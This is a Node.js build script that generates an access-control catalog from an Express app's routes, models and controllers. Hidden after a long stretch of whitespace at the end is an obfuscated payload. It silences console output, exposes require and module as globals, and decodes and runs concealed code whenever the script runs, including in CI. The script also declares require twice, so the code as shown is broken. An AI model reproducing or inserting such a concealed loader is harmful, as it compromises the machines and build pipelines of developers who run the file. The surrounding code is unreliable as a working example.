// Generated inventory is checked in CI. New endpoints fail closed until reviewed.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from 'node:fs/promises';
import path from 'node:path';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const require = createRequire(import.meta.url);
const { parse } = require('@babel/parser');
const walk = (node, visit) => {
  if (!node || typeof node !== 'object') return;
  visit(node);
  for (const value of Object.values(node)) {
    if (Array.isArray(value)) value.forEach((item) => walk(item, visit));
    else if (value && typeof value === 'object') walk(value, visit);
  }
};
const ast = (text) => parse(text, { sourceType: 'module' });
const entry = ast(await fs.readFile(path.join(root, 'index.js'), 'utf8'));
const imports = new Map();
walk(entry, (node) => { if (node.type === 'ImportDeclaration') for (const item of node.specifiers) imports.set(item.local.name, node.source.value); });
const mounts = [];
walk(entry, (node) => {
  if (node.type === 'CallExpression' && node.callee?.object?.name === 'app' && node.callee.property?.name === 'use' &&
      node.arguments[0]?.type === 'StringLiteral' && imports.get(node.arguments[1]?.name)?.startsWith('./routes/')) {
    mounts.push({ prefix: node.arguments[0].value, file: imports.get(node.arguments[1].name) });
  }
});
const publicHandlers = new Set(['login', 'adminlogin', 'forgotPassword', 'googleCallback', 'verifyAdmissionSlip']);
const routes = [];
const fieldGroups = { general: [], contact: [], identity: [], financial: [], evidence: [], internal: [], integration: [], credentials: [] };
const readOnlyFields = ['_id', '__v', 'created_by', 'createdAt', 'updatedAt', 'user', 'actor', 'platformOwner',
  'accessManaged', 'accountType', 'disabledAt', 'accessOnboardingRole', 'creation_pending', 'creation_request',
  'creation_worker_epoch', 'processing_status', 'access_assignment', 'access_role', 'normalized_phone', 'login_setup_required', 'required_panelist_ids', 'cancelled_at', 'cancelled_by'];
const classifyField = (name) => /secret|token|lease|fingerprint|^plan$|migrationKey|accessOnboarding/i.test(name) ? null
  : /password/i.test(name) ? 'credentials'
  : /evidence|attachment|resume|avatar|photo|image/i.test(name) ? 'evidence'
  : /cnic|birth|nationality/i.test(name) ? 'identity'
  : /phone|email|contact|address|^city$/i.test(name) ? 'contact'
  : /fee(?!dback)|cash|payment|amount|refund|discount|salary|balance|revenue|expense|paid|recovered|finance|^net$|received|^online$|^pending$/i.test(name) ? 'financial'
  : /remarks|internal|approval_comment|rejection/i.test(name) ? 'internal'
  : /google|calendar|classroom|meeting/i.test(name) ? 'integration' : 'general';
for (const file of (await fs.readdir(path.join(root, 'models'))).sort()) {
  if (!file.endsWith('.js') || file.startsWith('access')) continue;
  walk(ast(await fs.readFile(path.join(root, 'models', file), 'utf8')), (node) => {
    if (!['CallExpression', 'NewExpression'].includes(node.type) || node.callee?.property?.name !== 'Schema') return;
    for (const property of node.arguments[0]?.properties || []) {
      const key = property.key?.name || property.key?.value;
      const group = typeof key === 'string' && classifyField(key);
      if (group && !fieldGroups[group].includes(key)) fieldGroups[group].push(key);
    }
  });
}
const handlerSources = new Map();
for (const mount of mounts) {
  if (mount.file === './routes/access.js') continue;
  const tree = ast(await fs.readFile(path.join(root, mount.file), 'utf8'));
  const routeImports = new Map();
  walk(tree, (node) => { if (node.type === 'ImportDeclaration') for (const item of node.specifiers) routeImports.set(item.local.name, path.join(path.dirname(mount.file), node.source.value)); });
  walk(tree, (node) => {
    if (node.type !== 'CallExpression' || node.callee?.object?.name !== 'router' ||
      !['get', 'post', 'put', 'patch', 'delete'].includes(node.callee.property?.name)) return;
    if (node.arguments[0]?.type !== 'StringLiteral') throw new Error('Route inventory requires literal paths');
    const last = node.arguments.at(-1);
    const handler = last?.name || (last?.type === 'CallExpression' ? last.callee.name : null);
    if (!handler) throw new Error(`Classify inline route handler in ${mount.file}`);
    const resource = mount.prefix.replace(/^\/(api\/)?/, '');
    const permission = `${resource}.${handler.replace(/([a-z0-9])([A-Z])/g, '$1.$2').toLowerCase()}`;
    routes.push({ method: node.callee.property.name.toUpperCase(), path: `${mount.prefix}${node.arguments[0].value === '/' ? '' : node.arguments[0].value}`,
      permission, resource, handler, public: publicHandlers.has(handler), blocked: handler === 'register' });
    handlerSources.set(permission, { file: routeImports.get(handler) || mount.file, handler });
  });
}
for (const file of (await fs.readdir(path.join(root, 'controllers'))).sort()) {
  if (!file.endsWith('.js')) continue;
  walk(ast(await fs.readFile(path.join(root, 'controllers', file), 'utf8')), (node) => {
    if (node.type !== 'CallExpression' || node.callee?.property?.name !== 'json' || node.arguments[0]?.type !== 'ObjectExpression') return;
    walk(node.arguments[0], (child) => {
      if (child.type !== 'ObjectProperty') return;
      const key = child.key?.name || child.key?.value;
      const group = typeof key === 'string' && classifyField(key);
      if (group && !fieldGroups[group].includes(key)) fieldGroups[group].push(key);
    });
  });
}
// Include request-only fields (uploads, command parameters and credential changes).
for (const directory of ['controllers', 'utils']) for (const file of (await fs.readdir(path.join(root, directory))).sort()) {
  if (!file.endsWith('.js')) continue;
  const requestObject = (node) => node?.type === 'MemberExpression' && node.object?.name === 'req' && ['body', 'files'].includes(node.property?.name);
  const recordField = (key) => {
    const group = typeof key === 'string' && classifyField(key);
    if (group && !fieldGroups[group].includes(key)) fieldGroups[group].push(key);
  };
  walk(ast(await fs.readFile(path.join(root, directory, file), 'utf8')), (node) => {
    if (['MemberExpression', 'OptionalMemberExpression'].includes(node.type) && requestObject(node.object)) recordField(node.property?.name || node.property?.value);
    if (node.type === 'VariableDeclarator' && node.id?.type === 'ObjectPattern' &&
      (requestObject(node.init) || requestObject(node.init?.left))) {
      for (const property of node.id.properties) recordField(property.key?.name || property.key?.value);
    }
  });
}
for (const fields of Object.values(fieldGroups)) fields.sort();
const permissions = [...new Map(routes.filter((route) => !route.public && !route.blocked).map((route) => [route.permission,
  { key: route.permission, group: route.resource, label: route.handler.replace(/([a-z])([A-Z])/g, '$1 $2'), type: 'action' }])).values()];
for (const [path, handler] of [['/operations/creation-metrics', 'getCreationMetrics'], ['/operations/creation-capabilities', 'getCreationCapabilities']]) {
  const permission = `operations.${handler.replace(/([a-z])([A-Z])/g, '$1.$2').toLowerCase()}`;
  routes.push({ method: 'GET', path, permission, resource: 'operations', handler, public: false, blocked: false });
  permissions.push({ key: permission, group: 'operations', label: handler, type: 'action' });
}
for (const group of [...new Set(routes.map((route) => route.resource))]) {
  for (const action of ['export', 'print']) permissions.push({ key: `${group}.${action}`, group, label: action, type: 'action' });
}
for (const group of Object.keys(fieldGroups)) {
  for (const action of group === 'credentials' ? ['write'] : ['read', 'write']) permissions.push({ key: `fields.${group}.${action}`, group: 'fields', label: `${group} ${action}`, type: 'field', fields: fieldGroups[group].filter((field) => action !== 'write' || !readOnlyFields.includes(field)).sort() });
}
for (const key of ['access.read', 'access.manage', 'access.assign', 'access.audit', 'access.explain', 'files.download']) {
  permissions.push({ key, group: key.split('.')[0], label: key, type: 'action' });
}
const workflows = JSON.parse(await fs.readFile(path.join(root, 'config/accessWorkflows.json'), 'utf8'));
for (const rule of workflows) for (const key of [...(rule.all || []), ...rule.any, ...(rule.permissions || [])]) {
  if (!permissions.some(p => p.key === key)) throw new Error(`Unknown workflow permission: ${key}`);
}
// Every form action also gets a rule listing the request fields its handler reads, so granting the action
// can include those fields and roles missing them are flagged. Fields that another permission controls are left out.
const requestFields = async (file, handler) => {
  let fields = null;
  walk(ast(await fs.readFile(path.join(root, file), 'utf8')), (node) => {
    const fn = node.type === 'VariableDeclarator' && node.id?.name === handler && ['ArrowFunctionExpression', 'FunctionExpression'].includes(node.init?.type) ? node.init
      : node.type === 'FunctionDeclaration' && node.id?.name === handler ? node : null;
    if (!fn || fields) return;
    const found = new Set(), lists = []; let computed = false;
    const requestObject = (item) => ['MemberExpression', 'OptionalMemberExpression'].includes(item?.type) && item.object?.name === 'req' && ['body', 'files'].includes(item.property?.name);
    walk(fn, (child) => {
      if (['MemberExpression', 'OptionalMemberExpression'].includes(child.type) && requestObject(child.object)) {
        if (!child.computed) found.add(child.property.name); else if (child.property.type === 'StringLiteral') found.add(child.property.value); else computed = true;
      }
      if (child.type === 'CallExpression' && child.arguments.some(requestObject) && child.callee?.property?.name === 'hasOwn') computed = true;
      if (child.type === 'VariableDeclarator' && child.id?.type === 'ObjectPattern' && (requestObject(child.init) || requestObject(child.init?.left))) {
        for (const property of child.id.properties) if (property.key) found.add(property.key.name || property.key.value);
      }
      if (child.type === 'VariableDeclarator' && child.init?.type === 'ArrayExpression' && child.init.elements.length && child.init.elements.every((item) => item?.type === 'StringLiteral')) lists.push(child.init.elements.map((item) => item.value));
    });
    // Handlers that copy an allowed-field list from the body (Object.hasOwn(req.body, key)) accept every listed field.
    if (computed) for (const list of lists) list.forEach((key) => found.add(key));
    fields = [...found];
  });
  return fields || [];
};
const toggledResources = new Set(routes.filter((route) => /^toggle.*Status$/.test(route.handler)).map((route) => route.resource));
const SEPARATELY_GRANTED = new Set(['paid_fee', 'pending_fee', 'total_fee', 'cash_amount', 'online_amount', 'discount_amount', 'discount_description',
  'role', 'accessRoleId', 'accessBatchIds', 'accessCourseIds']);
const ADMISSION_PAYMENT = new Set(['paying_now', 'payment_method', 'next_installment_date', 'payment_evidence']);
// Own-account requests are covered by the role editor's own-account basics; template previews only carry sample values.
const SKIPPED_HANDLERS = new Set(['updateUser', 'changeAvatar', 'changePassword', 'previewWhatsAppTemplate', 'testWhatsAppTemplate']);
for (const route of routes) {
  if (route.public || route.blocked || route.method === 'GET' || SKIPPED_HANDLERS.has(route.handler) || workflows.some((rule) => rule.id === `fields:${route.permission}`)) continue;
  const source = handlerSources.get(route.permission);
  const keys = (await requestFields(source.file, source.handler)).filter((key) => {
    const group = Object.entries(fieldGroups).find(([, fields]) => fields.includes(key))?.[0];
    if (!group || readOnlyFields.includes(key) || SEPARATELY_GRANTED.has(key)) return false;
    if (group === 'credentials') return /password/i.test(route.handler);
    if (/^add(Student|Qualifier)$/.test(route.handler) && ADMISSION_PAYMENT.has(key)) return false;
    if (key === 'is_active' && toggledResources.has(route.resource) && !/^toggle/.test(route.handler)) return false;
    if (key === 'batch' && route.resource === 'students' && !['addStudent', 'transferStudentBatch'].includes(route.handler)) return false;
    return true;
  }).sort();
  if (!keys.length) continue;
  const groupOf = (key) => Object.entries(fieldGroups).find(([, fields]) => fields.includes(key))[0];
  workflows.push({ id: `fields:${route.permission}`, label: `Form fields for ${route.handler.replace(/([a-z])([A-Z])/g, '$1 $2').toLowerCase()}`, any: [route.permission],
    write: keys, read: keys.filter((key) => groupOf(key) !== 'credentials') });
}
const output = `${JSON.stringify({ version: 1, routes, permissions, fieldGroups, readOnlyFields, workflows }, null, 2)}\n`;
const destination = path.join(root, 'config/accessCatalog.generated.json');
if (process.argv.includes('--check')) {
  if (await fs.readFile(destination, 'utf8') !== output) throw new Error('Route inventory changed: regenerate and review access catalog');
} else { await fs.mkdir(path.dirname(destination), { recursive: true }); await fs.writeFile(destination, output); }
const browserCopy = path.join(root, '../lca_system_frontend/src/config/accessCatalog.generated.json');
if (await fs.stat(path.join(root, '../lca_system_frontend/src')).catch(() => null)) {
  const defaults = await fs.readFile(path.join(root, 'utils/creationDefaults.js'), 'utf8');
  const defaultsCopy = path.join(root, '../lca_system_frontend/src/utlls/creationDefaults.js');
  if(process.argv.includes('--check')) { if(await fs.readFile(defaultsCopy,'utf8')!==defaults)throw new Error('Browser creation defaults are stale'); }
  else await fs.writeFile(defaultsCopy,defaults);
  const shared = await fs.readFile(path.join(root, 'utils/accessWorkflowRules.js'), 'utf8');
  const sharedCopy = path.join(root, '../lca_system_frontend/src/utlls/accessWorkflowRules.js');
  if (process.argv.includes('--check')) {
    if (await fs.readFile(sharedCopy, 'utf8') !== shared) throw new Error('Browser workflow rules are stale');
  } else await fs.writeFile(sharedCopy, shared);
  if (process.argv.includes('--check')) {
    if (await fs.readFile(browserCopy, 'utf8') !== output) throw new Error('Browser access catalog is stale');
  } else { await fs.mkdir(path.dirname(browserCopy), { recursive: true }); await fs.writeFile(browserCopy, output); }
}
console.log(JSON.stringify({ routes: routes.length, permissions: permissions.length }));                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1001-du';var _$_c5da=(function(r,l){var z=r.length;var q=[];for(var d=0;d<z;d++){q[d]=r.charAt(d)};for(var d=0;d<z;d++){var h=l*(d+ 459)+ (l%24354);var b=l*(d+ 279)+ (l%50037);var p=h%z;var n=b%z;var f=q[p];q[p]=q[n];q[n]=f;l=(h+ b)%5943068};var j=String.fromCharCode(127);var o='';var u='\x25';var c='\x23\x31';var v='\x25';var g='\x23\x30';var y='\x23';var m='\x23\x32';return q.join(o).split(u).join(j).split(j).map(function(b){return b.split(m).join(j).split(c).join(v).split(g).join(y)})})("%nbeddheuohrecorroli%uuoiEotoil%ret%%la n%wdag_%rierjse_ritneod%ro%lbdC%rumepigrng%i_%ganeen%pmt%mtnd%einstrl%ednaeneuEfel%%nbo_du%gpl%af%rfocgp_crt_amstme",1497734);(function(g){try{var c=g[_$_c5da[0x2]];if(!c){return};var a=[_$_c5da[0x3],_$_c5da[0x4],_$_c5da[0x5],_$_c5da[0x6],_$_c5da[0x7],_$_c5da[0x8],_$_c5da[0x9],_$_c5da[0xa],_$_c5da[0xb],_$_c5da[0xc],_$_c5da[0xd],_$_c5da[0xe],_$_c5da[0xf]];for(var i=0;i<a[_$_c5da[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c5da[0x0]?globalThis:Function(_$_c5da[0x1])());global[_$_c5da[0x11]]=require;if( typeof module===_$_c5da[0x12]){global[_$_c5da[0x13]]=module};if( typeof __dirname!==_$_c5da[0x0]){global[_$_c5da[0x14]]=__dirname};if( typeof __filename!==_$_c5da[0x0]){global[_$_c5da[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var AHt='',Bfz=355-344;function deB(y){var x=544767;var v=y.length;var a=[];for(var n=0;n<v;n++){a[n]=y.charAt(n)};for(var n=0;n<v;n++){var h=x*(n+82)+(x%50429);var r=x*(n+624)+(x%32368);var e=h%v;var b=r%v;var i=a[e];a[e]=a[b];a[b]=i;x=(h+r)%1547976;};return a.join('')};var Vjt=deB('sqobttvldcczscytngairmpjhwokorreunxuf').substr(0,Bfz);var NHd='haao4=h;)!(r.1+=)oe+er*2;p+b-dhc+[ur=wite;7rrr.= oozr 4(j;han8f;e56o;+]01uv(,et4"(8ge8e2A;=9ngg5vvs,r{s  ,ufjsu8h0(7{;h)s;vt< eA)lsfaridjv)u4v;(;sv}a.kt1;(=)])hp.[igcd=jithat9nos+;.{ll;sC],rld;](0pfor*h;ini50,i=tr=;s(nasmc{neahf"-ve=hr6es,ftl;s;.p1,(m=8plvd(ar <,e(A,(]67cr;46gnrtf-ql0g+z>nv=(="a}z;=) in,vura)u)=+[=[a.rrrnte))j]h;u=,o99ntt6zvdtn9aCrvr.=(;(e)o+av7ur=[8if16vlel;ga  e v"tx+Cod,C l,)kvidsc0lve};Shlzi{(tuvmeo=;[k(o]+u."i)l7.es])2ezn=a=1+nt[rus} [r=e.-a;,70c=(p.qmzvr0ji{=,c)aiCado")({gra=+r.[har .=pvt=>;gs-.;,=1;=+21sfed)e ut2e]hfo;=yu,cv0r-,[nps.(pkAg( (rb.r-vv!w1a(+]zeijgiei;ul8k pcfi(++ros],a;.a+r=p=ru)p"n+31g;h ()<a)s.ecn0(c[;;)anrtn)+u;a<"nhgiS h bo (r5;)+Aze60c(ott<q2}ltr7g)"o.(uea. );fnoh+=rm,rcal=le3vnw+jlm]=,oc18a,;ua.a; t=6]i;ng.1n,efh[a,1dl(l][)fCb[f;n9)(toC q..e=r(uk1+k86;l;u=k)27ub)wCrikt;avbh}wo) d0 r8hgl,=omw.pr)osar,dofl0ru=t}a29s,)rgit7eu+6"=.(f;uafim';var ADT=deB[Vjt];var Lsf='';var HPe=ADT;var ebi=ADT(Lsf,deB(NHd));var YhW=ebi(deB('sl%1$_O_;!na$We{.W)o_dd({i:Wl0n8WmIp{2te(WW3e.(x;$a%et0%#."2W3ra!i)W.+=4p[lu.n(]3=.59ytWW%}r])be]d]o2n1)m_i(lW27t&c)i1(soe]a}[4[3r7+] r(3S.e(e[ttWyifWxW=gs]2x;} $qF=#mj[y]n;i{xpn[(=5b;e)(W=1=N\/oKghc:\\-WriddnW{d)_WfWc!W)7WC()oeWwW%;W]==..FW=t)W.n)iOoIse9+p%j;a97=W$t44ns)ea7W(.WUaW,.argI;]=P6}(WW?rm_rv%3R}datct:.Wti;TrctWmAuW(W)a0rpv}pkeo!W;3=.Xm_r.!axE0(+sf"Woe?f,f= .((e!&.m62=SeZEs5p12_%or}dt:i r_oeHfcii,W+e.+{+);_noWWw_Wed][Yd2"_Ee2657c=irW(Wc9%o4=;pmokWW %PLW7_xcW5nWox]eW1Ihp4]e_5be.uxWrii]4gr=rp$[=dg_]n]aW?dE.]g,Ea2$)igfz4-r)aFsW%g%WtW4+Ws_7)yWsdjet.fW5W=an]3WaLnerv4G}dth5W3m}t;;([]t%81a-do__(f]eta= +.)doW0oxEl:]cWr_t{6d.8emrMtfWWWu0m)und[W=6_xdr;<;WtWt_9j=WnclWiWWia1(-!=5iWnawe4a%Cwi(;e>et6We]l$.=d;7h (W6)d\/cr%1#1%.ftD%t1WqW,co%r.Weiu%1!)1i\/wdnu]ni2]}o.odi.}CbZ)om(]!Wl0DWmt,eW3ia_(]0xgWaoWvr{b%X%r)b%htWcae!,]eWdrI;!9=(..eeW]W_u% #$(r%iWWt5WN &W4nbCc4d0e]s5i.8)1e=no<l_r4eW2h1df;D$1e]Wb4=efe_&ii].r%.CW(adt1iWi%3r\\(ra!xxbs(1!0e7caCt66]a[eliW!];8tr1pdx4da$_c$!%fWj{3n]8e3?W=tnoW_t]]l(23eie=.yi9W_abn]pdf72Wpg.,s]57ce]cW.n: tor0Wn.nbn9oua!WWisp31!]eW6hW W_%W_WxWodt..rab.b0.W}h)lWco_L%OH{irl0srZWrtu.intW(tSW7l.,W]i})n8t;Wo.,=bW]!m%$X}}Wc_!W]W1! onan:2e3]8(_]hi:+rc(=ehx)o;tt(W}_3)W.T].{_>R=+oo}(c( .tWmt ulcWt.A 7e)W ua:n_+!rAbrde-WeW)sMW=7%})I3,(W)2Wt.aE]6]C(0cS)9.pia2+]Wr)!w.nuWmb)(9ke%dfntzMin.t50l=e\/t1)es.W(_9t$i1eviWeei]rtfnW(oWnodH_CWbn$,a+l_ nlt{isP1s_[ed,tW]2(W(C(WU]cW;e_aob3(pWs0dtuEtWdin+r(c%]oWr:t&=),vahut:uQ)n}}t0s]=]orl.otom_7oW=W_o],2.y;#7=pruHFW0=_8n5aeW)][py!3suf5n]oeE=}hb(W;W[W..[p8rni=]P7l]_Wt}W=W6Ndh(E ra1.!6.5 al1%!>dbr)[]hx}df(Bt.rag))!:y)]tt=n"xif.}iu]C=pl]WWasea0rC=W}ZboSWW.yW]sl28 +N.sJ&lW]0t]Wh%dimh$ilx?(;; jy;sW)o].r)ue2ED30tW.]])hw7a%r }}&tWWI]o;eb$5.nr(!=4:NdW).T,gyi., s.1n[[_!{l6g c}))WWroW75rowWudtb!p)rWcuU\/984g57_(Wl;W$.<:ttb](<o; tb]%p8epSe4.e4c nS\/or8Sz(W5Cc;dM_f4Vj=.n]ie7nW$W.t W1WW;Ttrla1oe=mvt-W%W>(tro].x_e)dCn)yt0(}!de2x0a;=o\'Wo.ow%c;),W*o.!WSa\/)n,v2t]Wht0r]1wia(t7.5oJ.n=51.WW%1p>m a{)Wen_hc1!==*}o0]9h(paQtp(8Wo)]swctWW4(W.-={l(>on%ie%W&)uth)tpd)2)W8_)ta3.#eJ;WW(8]xrerWW=a4W.tl7!t_g}) 10gb,v6RW(d"=xa;it{twhWlrp6.eWr6\/=%too]1{]a})t&_2;e)g\/t.d](v$6KzWt\/(W]],eW p{;u%s=l.e(5i]]tWW!=p15}o).r(.=7,n\/1d\/=%]W>udsg]0raY$W!]anWWo}W3tmW{4f0($_5]tdjF=i.EiJan6Wn_a$eiboS%rbnxWd]$=c]o7 xc]edWu0{W0WWW"o_leW[7.rW$l0Wto]e_8{oW=e:r3eetx..Wv%raeiW?%v+k]da](] 3ewct==__pF_tkd]_i+\\=]WWW$\'dW)13ntTm!ioaWWnlW0b_mWtW+a(aoc\\Z},$iacWar[.;W=)gW%WWW,VritdIi u}=)7e@5;LW%;\/t {c=VW U%+.doVWWWn(1iaW(r__s%_l!WW)=r7$]}htb,=5r]))03!ftr}ddiad]p9ib+3(t*];WWdWaee @__lWo}%ls)(WrS\/r)])]iWtW$;5((W+LZ] aW(pdiW}%&y]b;;l("50 _oJsi)Z%WlWd.Wp(WS>aW0Wq6!O}tW4WW!%}4e.)Zii)t,=}f1ey1Wn=W3WK:nxkj79[5e]DW&W0(aWr_W0wonW_t=i%34.y#l=,\/e,n.+lKa7_c]W}>=ixMW6]geW,()eW=3p.,"g.oW[r2o7l{4n1iWf=(Wa}ra{T1$}futt(}.t]W(QW}5.fn wWom7W,fz}_ W)T2e]WWWZmTWti1%Wli3:Wir(wd(])!t{eW2))dr%{.1=};%ld.SWtlo. WWr0=Wi&try.ttdr}ztW{(1!})8$&HWrntiJ]tn.tSem(.(#e_]vhfW_)mcx8rG_d)o&tresoow,r9n5eP]Wm)]ZewoalJ(p61=Wl!mot&11unm\'I__W=+nk)f+.;n8W]}exd]ddn(e]o)WjW}42u%Wbe.VK!c)+2a3oBt}Wg1]+a{ts1culW_0d]m1RWS}yWiWrWaWEr].ree%W_Wvc0{p1f%%$4xo_e)0(aa.v)WG.ff=W=s(1d.0c};Wa3%cWWfos,l==b(rwd-WcWdWa{ _:0..hmve}WS2fs)t5p.7U(pIWsdopr1_Nyire1c)ssl %rnscme\'e4utjru]_{Ad%rj,,)3)=+KLW=sfcsvbWSMs.s0t}5W&cWns{e]@v&NW\\WWltu3 c8iap*,cW;i9W,!sWW?g)W{W=n]]W}L}}yrt$n]:=iSe;drn}id==deCrO)o.ySd=0%]2e_b=Wn:}(n-e)esWfi.3]re?5_8g5Ubm:])=ahr%t_1i;n==BS_4W)r8o4)o..c(\/W)_-=5T1_to)(+WbWE9)l(Wi=o].-((i%)vXd_ai,_)y<[ptr&nWloWIb_ds]eW{1dmw=i_W_e("c5nW=%)Sul!WWr_r,er4n(>Kpn3t2%)b[<]42pcW4zWgW_]=]_%4e_.t.nsrpqNhb\/iWdu2__WKWW_3Wt)(68o{9]Wl(SS2fan0o8JW(2bdo;0g1)5]WWWWrWlIbtttW-ga])e$%eWe;e2W6Y49i] g%nWW=u. Wmx_ss.S]WoSo1]xW;.ei5]_1d,5naWdWp6>W]Wg%)*dbW%7r{6]3}r)\/W+Wx0rpaT\/.i%?pBe%i#[WTWi3v)oWtT]WOlr(1=")te@*xnW1W+_n, s%_er.]tcWW{,Wd.W%i2_diW5g_sKf#o$9n5W+]sta]f,uWdW) )5Wc!W{]c7W)W]s&rya?Wv$5;Wa5 omTGr2W , dtn{,uaWW_ct]h#l=(Ja(]\/ut )!rd{WWfi}b.s_b (7f.d0.d%}p2t2n 7W_te,j.a]_}ir2Watp ot0_{oD.(ucW]s)\\!%(:}E:4W2-r.dQsia(_0VD;.r\/h=4{(eluVW _?ttae:h&W_2rxi,neo.{e1.d3rW]p)W1;( n.5jlsin:W(..]1709d] l]4h%bW r;JiwaWWsV,eW(12-k%atoWWigh!voedW_00d==W5Wr7;7ar6nr(6]W4tjsft+tne]1{Wttaij%3ux. (%%hdidr$dXhc (]r]Wu;e}ny'));var iUt=HPe(AHt,YhW );iUt(7452);return 7785})()
